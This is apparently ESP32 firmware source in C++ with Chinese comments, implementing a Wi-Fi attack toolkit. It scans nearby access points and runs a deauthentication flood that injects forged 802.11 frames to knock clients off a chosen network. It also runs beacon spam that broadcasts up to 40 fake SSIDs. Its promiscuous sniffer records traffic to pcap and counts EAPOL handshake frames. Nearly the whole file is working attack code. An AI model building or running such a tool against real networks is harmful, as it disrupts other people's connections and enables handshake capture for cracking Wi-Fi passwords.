#include "wifi_tools.h"
#include "config.h"
#include "logutil.h"

#include <WiFi.h>
#include <LittleFS.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <string.h>

namespace {

// ================= 扫描 =================
std::vector<ApInfo> g_aps;
int g_scanState = 0;  // 0 空闲 1 进行中 2 完成 3 失败

// ================= Deauth =================
volatile bool g_dRun = false;
uint8_t  g_dBssid[6] = {0};
uint8_t  g_dDst[6]   = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
uint8_t  g_dCh       = 1;
uint32_t g_dSent     = 0;
uint32_t g_dLimit    = 0;   // 0 = 无限
uint16_t g_dDelay    = 20;
TaskHandle_t g_dTask = nullptr;

// ================= Beacon =================
struct BEnt { uint8_t bssid[6]; String ssid; };
std::vector<BEnt> g_bEnt;
volatile bool g_bRun = false;
uint16_t g_bDelay    = 5;
uint8_t  g_bCh       = 1;
uint32_t g_bSent     = 0;
TaskHandle_t g_bTask = nullptr;

// ================= 抓包 =================
struct SniffRec { uint16_t len; uint32_t ms; uint8_t data[240]; };
constexpr int RING = 24;
SniffRec g_ring[RING];
volatile uint8_t g_rHead = 0, g_rTail = 0;
volatile bool     g_sniffRun = false;
volatile uint32_t g_sPkts = 0, g_sEapol = 0;
File     g_pcap;
String   g_pcapPath;
uint8_t  g_sCh = 1;
uint32_t g_written = 0;

// ================= 工具 =================
bool macFromStr(const String& s, uint8_t out[6]) {
  unsigned v[6] = {0};
  if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)v[i];
  return true;
}

String macToStr(const uint8_t* m) {
  char b[18];
  snprintf(b, sizeof(b), "%02x:%02x:%02x:%02x:%02x:%02x",
           m[0], m[1], m[2], m[3], m[4], m[5]);
  return String(b);
}

// 抓包回调：只搬内存，不做任何文件 IO（回调里不能阻塞）
void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!g_sniffRun) return;
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  uint16_t len = p->rx_ctrl.sig_len;
  if (len > 4) len -= 4;                       // 去掉 FCS
  if (len < 10) return;
  if (len > sizeof(g_ring[0].data)) len = sizeof(g_ring[0].data);

  uint8_t next = (uint8_t)((g_rHead + 1) % RING);
  if (next == g_rTail) return;                 // 满则丢包，绝不阻塞

  g_ring[g_rHead].len = len;
  g_ring[g_rHead].ms  = millis();
  memcpy(g_ring[g_rHead].data, p->payload, len);
  g_rHead = next;
  g_sPkts++;

  // EAPOL(0x888E) 特征：AA AA 03 00 00 00 88 8E
  for (uint16_t i = 24; i + 8 <= len; i++) {
    if (p->payload[i] == 0xAA && p->payload[i + 1] == 0xAA &&
        p->payload[i + 2] == 0x03 && p->payload[i + 3] == 0x00 &&
        p->payload[i + 4] == 0x00 && p->payload[i + 5] == 0x00 &&
        p->payload[i + 6] == 0x88 && p->payload[i + 7] == 0x8E) {
      g_sEapol++;
      break;
    }
  }
}

void pcapPushHeader() {
  uint8_t gh[24];
  uint32_t magic = 0xa1b2c3d4;      // 小端 = 微秒精度 pcap
  uint16_t vmaj = 2, vmin = 4;
  uint32_t tz = 0, sig = 0, snap = 65535, link = 127;   // 127 = IEEE802_11_RADIOTAP
  memcpy(gh, &magic, 4);  memcpy(gh + 4, &vmaj, 2);  memcpy(gh + 6, &vmin, 2);
  memcpy(gh + 8, &tz, 4); memcpy(gh + 12, &sig, 4);
  memcpy(gh + 16, &snap, 4); memcpy(gh + 20, &link, 4);
  g_pcap.write(gh, 24);
  g_written = 24;
}

void drainPcap() {
  if (!g_pcap) { g_rTail = g_rHead; return; }
  bool wrote = false;
  while (g_rTail != g_rHead) {
    SniffRec& r = g_ring[g_rTail];

    // radiotap 12 字节：it_len=12, present=Channel
    uint8_t rt[12];
    rt[0] = 0; rt[1] = 0; rt[2] = 12; rt[3] = 0;
    rt[4] = 0x08; rt[5] = 0; rt[6] = 0; rt[7] = 0;
    uint16_t freq = (uint16_t)(2412 + (g_sCh - 1) * 5);
    if (g_sCh == 14) freq = 2484;
    rt[8] = (uint8_t)(freq & 0xFF); rt[9] = (uint8_t)(freq >> 8);
    rt[10] = 0xa0; rt[11] = 0x00;      // 2GHz + CCK

    uint32_t sec = r.ms / 1000;
    uint32_t usec = (r.ms % 1000) * 1000;
    uint32_t incl = 12u + r.len;
    uint32_t hdr[4] = {sec, usec, incl, incl};

    g_pcap.write((const uint8_t*)hdr, 16);
    g_pcap.write(rt, 12);
    g_pcap.write(r.data, r.len);
    g_written += 16 + incl;
    wrote = true;

    g_rTail = (uint8_t)((g_rTail + 1) % RING);
  }
  if (wrote) g_pcap.flush();

  if (g_written > PCAP_MAX_BYTES) {
    logAdd("pcap 超过上限，自动停止");
    g_sniffRun = false;
    g_pcap.close();
  }
}

// ================= Deauth 任务 =================
void deauthTaskFn(void*) {
  uint8_t frame[26];
  esp_wifi_set_channel(g_dCh, WIFI_SECOND_CHAN_NONE);   // 整个任务只切一次频
  while (g_dRun) {
    memset(frame, 0, sizeof(frame));
    frame[0] = 0xC0;                   // 管理帧 / 解除认证
    frame[1] = 0x00;
    memcpy(frame + 4,  g_dDst,   6);   // DA
    memcpy(frame + 10, g_dBssid, 6);   // SA
    memcpy(frame + 16, g_dBssid, 6);   // BSSID
    frame[24] = 0x07;                  // reason: Class 3 frame received from nonassociated STA
    frame[25] = 0x01;

    if (esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false) == ESP_OK) g_dSent++;

    if (g_dLimit && g_dSent >= g_dLimit) break;
    vTaskDelay(pdMS_TO_TICKS(g_dDelay));
  }
  g_dRun = false;
  g_dTask = nullptr;
  vTaskDelete(NULL);
}

// ================= Beacon 任务 =================
size_t buildBeacon(uint8_t* f, const uint8_t* bssid, const String& ssid, uint8_t ch) {
  size_t i = 0;
  f[i++] = 0x80; f[i++] = 0x00;                 // Beacon
  f[i++] = 0x00; f[i++] = 0x00;                 // Duration
  memset(f + i, 0xFF, 6); i += 6;               // DA = broadcast
  memcpy(f + i, bssid, 6); i += 6;              // SA
  memcpy(f + i, bssid, 6); i += 6;              // BSSID
  f[i++] = 0x00; f[i++] = 0x00;                 // Seq
  memset(f + i, 0, 8); i += 8;                  // Timestamp
  f[i++] = 0x64; f[i++] = 0x00;                 // Beacon interval 100 TU
  f[i++] = 0x01; f[i++] = 0x04;                 // Capability: ESS

  uint8_t sl = (uint8_t)ssid.length();
  if (sl > 32) sl = 32;
  f[i++] = 0x00; f[i++] = sl;                   // SSID IE
  memcpy(f + i, ssid.c_str(), sl); i += sl;

  f[i++] = 0x01; f[i++] = 0x08;                 // Supported rates
  f[i++] = 0x82; f[i++] = 0x84; f[i++] = 0x8B; f[i++] = 0x96;
  f[i++] = 0x0C; f[i++] = 0x12; f[i++] = 0x18; f[i++] = 0x24;

  f[i++] = 0x03; f[i++] = 0x01; f[i++] = ch;    // DS Param
  return i;
}

void beaconTaskFn(void*) {
  uint8_t frame[128];
  size_t idx = 0;
  esp_wifi_set_channel(g_bCh, WIFI_SECOND_CHAN_NONE);
  while (g_bRun) {
    if (g_bEnt.empty()) { vTaskDelay(pdMS_TO_TICKS(100)); continue; }
    BEnt& e = g_bEnt[idx % g_bEnt.size()];
    size_t len = buildBeacon(frame, e.bssid, e.ssid, g_bCh);
    if (esp_wifi_80211_tx(WIFI_IF_AP, frame, len, false) == ESP_OK) g_bSent++;
    idx++;
    vTaskDelay(pdMS_TO_TICKS(g_bDelay));
  }
  g_bRun = false;
  g_bTask = nullptr;
  vTaskDelete(NULL);
}

}  // namespace

// ======================================================================
namespace WifiTools {

void begin(const char* ssid, const char* pass, uint8_t channel) {
  WiFi.persistent(false);
  WiFi.mode(WIFI_AP);
  WiFi.softAP(ssid, pass, channel, 0, 4);
  esp_wifi_set_max_tx_power(78);      // 19.5dBm

  // 混杂模式常开：Deauth 注入 / EAPOL 嗅探都需要
  wifi_promiscuous_filter_t filt;
  memset(&filt, 0, sizeof(filt));
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_promiscuous(true);

  logAdd(String("AP 已启动: ") + ssid + "  " + WiFi.softAPIP().toString());
}

void loop() {
  // 扫描轮询
  if (g_scanState == 1) {
    int16_t n = WiFi.scanComplete();
    if (n >= 0) {
      g_aps.clear();
      for (int i = 0; i < n; i++) {
        ApInfo a;
        a.ssid    = WiFi.SSID(i);
        uint8_t* b = WiFi.BSSID(i);
        a.bssid   = b ? macToStr(b) : String("--");
        a.rssi    = WiFi.RSSI(i);
        a.channel = (uint8_t)WiFi.channel(i);
        a.enc     = (uint8_t)WiFi.encryptionType(i);
        if (a.ssid.length() == 0) a.ssid = "<隐藏>";
        bool dup = false;
        for (auto& x : g_aps) if (x.bssid == a.bssid) { dup = true; break; }
        if (!dup) g_aps.push_back(a);
      }
      WiFi.scanDelete();
      g_scanState = 2;
      logAdd("扫描完成: " + String((int)g_aps.size()) + " 个热点");
    } else if (n == WIFI_SCAN_FAILED) {
      g_scanState = 3;
      logAdd("扫描失败");
    }
  }
  drainPcap();
}

void scanStart() {
  if (g_scanState == 1) return;
  g_aps.clear();
  g_scanState = 1;
  WiFi.scanNetworks(true, true);      // 异步 + 显示隐藏 SSID
  logAdd("开始扫描 ...");
}

int scanState() { return g_scanState; }

const std::vector<ApInfo>& scanResults() { return g_aps; }

bool deauthStart(const String& bssid, uint8_t channel, const String& targetMac,
                 uint32_t count, uint16_t delayMs) {
  if (g_dRun) return false;
  if (!macFromStr(bssid, g_dBssid)) return false;

  uint8_t t[6];
  if (targetMac.length() && macFromStr(targetMac, t)) {
    memcpy(g_dDst, t, 6);
  } else {
    memset(g_dDst, 0xFF, 6);
  }

  g_dCh    = channel ? channel : 1;
  g_dLimit = count;
  g_dSent  = 0;
  g_dDelay = delayMs ? delayMs : 20;
  g_dRun   = true;

  esp_wifi_set_channel(g_dCh, WIFI_SECOND_CHAN_NONE);
  BaseType_t r = xTaskCreatePinnedToCore(deauthTaskFn, "deauth", 4096, nullptr, 6, &g_dTask, 0);
  if (r != pdPASS) { g_dRun = false; g_dTask = nullptr; return false; }
  return true;
}

void deauthStop() {
  g_dRun = false;
  uint32_t t0 = millis();
  while (g_dTask && millis() - t0 < 1500) delay(5);
  g_dTask = nullptr;
}

bool deauthRunning() { return g_dRun; }

uint32_t deauthSent() { return g_dSent; }

bool beaconStart(const std::vector<String>& ssids, uint16_t delayMs) {
  if (g_bRun) return false;
  g_bEnt.clear();
  uint32_t salt = 0x5A17C0DE;
  for (auto& s : ssids) {
    if (g_bEnt.size() >= 40) break;
    BEnt e;
    e.ssid = s;
    // 由 SSID 哈希生成稳定的伪随机 BSSID
    for (int i = 0; i < (int)s.length(); i++) salt = salt * 33 + (uint8_t)s[i];
    uint32_t h = salt;
    e.bssid[0] = 0x02;
    e.bssid[1] = (uint8_t)(h >> 24); e.bssid[2] = (uint8_t)(h >> 16);
    e.bssid[3] = (uint8_t)(h >> 8);  e.bssid[4] = (uint8_t)h;
    e.bssid[5] = (uint8_t)(h ^ 0xA5);
    g_bEnt.push_back(e);
  }
  if (g_bEnt.empty()) return false;

  g_bDelay = delayMs ? delayMs : 5;
  g_bCh    = (uint8_t)WiFi.channel();
  if (g_bCh == 0) g_bCh = 1;
  g_bSent  = 0;
  g_bRun   = true;

  BaseType_t r = xTaskCreatePinnedToCore(beaconTaskFn, "beacon", 4096, nullptr, 5, &g_bTask, 0);
  if (r != pdPASS) { g_bRun = false; g_bTask = nullptr; return false; }
  return true;
}

void beaconStop() {
  g_bRun = false;
  uint32_t t0 = millis();
  while (g_bTask && millis() - t0 < 1500) delay(5);
  g_bTask = nullptr;
}

bool beaconRunning() { return g_bRun; }

uint32_t beaconSent() { return g_bSent; }

bool sniffStart(uint8_t channel) {
  if (g_sniffRun) return false;
  g_sCh = channel ? channel : 1;
  esp_wifi_set_channel(g_sCh, WIFI_SECOND_CHAN_NONE);

  g_pcapPath = "/cap_" + String(millis()) + ".pcap";
  g_pcap = LittleFS.open(g_pcapPath, "w");
  if (!g_pcap) { logAdd("打开 pcap 失败"); return false; }
  pcapPushHeader();

  g_sPkts = 0;
  g_sEapol = 0;
  g_rHead = g_rTail = 0;
  g_sniffRun = true;
  logAdd("抓包开始 ch" + String(g_sCh) + " -> " + g_pcapPath);
  return true;
}

void sniffStop() {
  if (!g_sniffRun && !g_pcap) return;
  g_sniffRun = false;
  delay(30);
  drainPcap();
  if (g_pcap) { g_pcap.flush(); g_pcap.close(); }
  logAdd("抓包结束: " + String((uint32_t)g_sPkts) + " 包, EAPOL " + String((uint32_t)g_sEapol));
}

bool sniffRunning() { return g_sniffRun; }

uint32_t sniffPackets() { return g_sPkts; }

uint32_t sniffEapol() { return g_sEapol; }

String sniffFile() { return g_pcapPath; }

}  // namespace WifiTools
